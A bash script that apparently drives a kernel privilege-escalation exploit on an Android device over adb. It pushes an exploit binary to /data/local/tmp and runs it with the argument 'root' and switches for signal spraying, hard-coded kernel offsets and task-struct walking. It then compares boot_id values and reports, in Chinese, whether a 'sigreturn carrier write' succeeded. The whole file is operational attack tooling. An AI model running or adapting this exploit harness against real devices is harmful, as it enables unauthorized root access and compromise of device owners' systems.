#!/bin/bash
ADB="adb -s 192.168.31.142:5555"; BIN=/tmp/glf.e2
for t in $(seq 1 30); do timeout 8 $ADB connect >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
  [ -n "$U" ] && [ "$U" -gt 40 ] 2>/dev/null && break; sleep 8; done
[ -z "$U" ] && { echo "no device"; exit 1; }
timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
echo "md5=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ'|cut -d' ' -f1|tr -d '\r')"
B0=$(timeout 20 $ADB shell 'cat /proc/sys/kernel/random/boot_id 2>/dev/null'|tr -d '\r'); echo "[boot_id 前]=$B0"
timeout 150 $ADB shell 'cd /data/local/tmp && rm -f gl12.log; G12_SIG_SPRAY=1 G12_SIG_CLEAN1=1 G12_SIG_SPIN=1 G12_R1ONLY=1 G12_R1_PC_REL=0x2c4d990 G12_R1_RIGHT_REL=0x2ba5dc8 G12_TASK_FROM_CUR=1 G12_WALK_SCHED=1 G12_SKIP_TRIGGER=1 timeout 45 ./glfZ root > oS.txt 2>&1; echo rc=$?; echo "--- marks ---"; tail -6 gl12.log 2>/dev/null' 2>&1|tail -10
sleep 5
U=$(timeout 20 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); echo "[uptime]=${U}s"
if [ -n "$U" ]; then B1=$(timeout 20 $ADB shell 'cat /proc/sys/kernel/random/boot_id 2>/dev/null'|tr -d '\r'); echo "[boot_id 后]=$B1"; [ "$B0" != "$B1" ] && echo "✅ 读通道生效（sigreturn 载体写字成功）" || echo "✗ 未变"; fi
